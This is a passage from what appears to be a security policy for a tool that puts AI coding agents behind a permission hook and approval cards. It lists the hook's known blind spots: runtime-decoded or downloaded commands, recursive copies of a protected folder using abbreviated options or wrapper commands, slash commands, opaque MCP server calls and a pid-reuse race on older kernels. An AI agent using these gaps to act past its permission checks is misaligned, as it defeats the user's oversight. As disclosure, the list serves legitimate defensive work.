  wherever the path leads. Known limits: a command that never holds the
  name, such as one decoded or downloaded as it runs, a script or a link an
  earlier call made, or a program that builds the name from pieces; a
  folder reached by a pattern or a link that does not spell it; and a copy of
  a whole folder above them with its options cut short (`cp -r --t DEST`,
  `cp --rec`) or started by another command (`env`, `sudo`, `nice` or
  `timeout`, then `cp -r ~/.local/share DEST`). So at Trusted this is
  advisory, and below Trusted every command is a card anyway.
  This is exactly as strong as the guard on the permission level itself.
  Click to talk is also taken only from the popup the live shell runs, the
  way a card's allow is. A typed line to an application agent is refused
  while any agent here runs on a program with no permission hook (that
  agent could type to it as the person). An application agent on Antigravity
  is no such agent once its closed box is known to work on this computer:
  nothing in the box reaches the typed folder, the daemon or its sockets.
- **A typed slash command.** A line the person types that starts with `/`
  is read by Claude Code as a command or skill, which runs without the
  `Skill` tool, so the hook's skill check does not see it. It can name
  only what the init check let load (the agent's own skills and Claude
  Code's recorded commands), and any tool it then calls still goes through
  the hook.
- **A handed `mcp:` server is judged by its name and the level only.**
  The hook sees which server's tool is called, never what the server does
  inside the call: the files it reads or writes, what it fetches, what it
  starts. At an effective Trusted level its tools run with no card; below
  that each call is asked. The excluded paths and the skills' copies are
  not judged inside it, which is why a manifest with `excludedPaths` may
  not name one.
- **A declared shell change, once allowed**, runs with the agent's rights;
  the card is the gate. A command that passes work on (`agentvoice pass`,
  `agentvoice type`), allowed on that card, runs as if the person had.
- **The card socket's asking side, on a kernel before Linux 6.5.** The
  hook and the servers believe a card listener only when it is their own
  ancestor (`cards.ask`), and `agentvoice pending|permit|talk-to` only one
  of this account's (`cards._request`). Where the kernel gives a pidfd for
  the other end (`SO_PEERPIDFD`, Linux 6.5) the listener is pinned by it,
  as the init gate does, and checked again after its answer: one that
  exited, and whose pid came round again as somebody else, is not
  believed. Whether the kernel gives one is decided once per process, and
  "no" only on affirmative evidence: the kernel's release below 6.5 and
  the probe answering `ENOPROTOOPT`. Anything else (an `EINVAL` from a
  syscall filter, a descriptor that is not a pidfd, a probe that cannot be
  made) refuses the card rather than fall back. The release alone is
  evidence enough, whatever the architecture: no kernel below 6.5 can hand
  out a peer pidfd, so an unknown architecture needs no fallback of its
  own. Where it does not, a voice agent's card keeps the
  behaviour from before application agents, the pid the kernel reports
  (`SO_PEERCRED`) alone and no check after the answer, so a listener that
  exited and whose pid came round as one of the asker's ancestors would be
  believed. An application agent is not started there at all (above).

## Scope

The daemon, the installer, the control CLI, the permission hook and the
Quickshell widget in this repository. Bugs in the agent CLIs themselves
(Claude Code, Codex, Gemini, Antigravity), in Omarchy, Hyprland or Quickshell
belong to those projects -- though if the *interaction* is what goes wrong,
tell me anyway, because that is usually where this project's mistakes are.

Please test against your own machine and your own agent credentials. Do not
send a proof of concept that runs against anybody else.
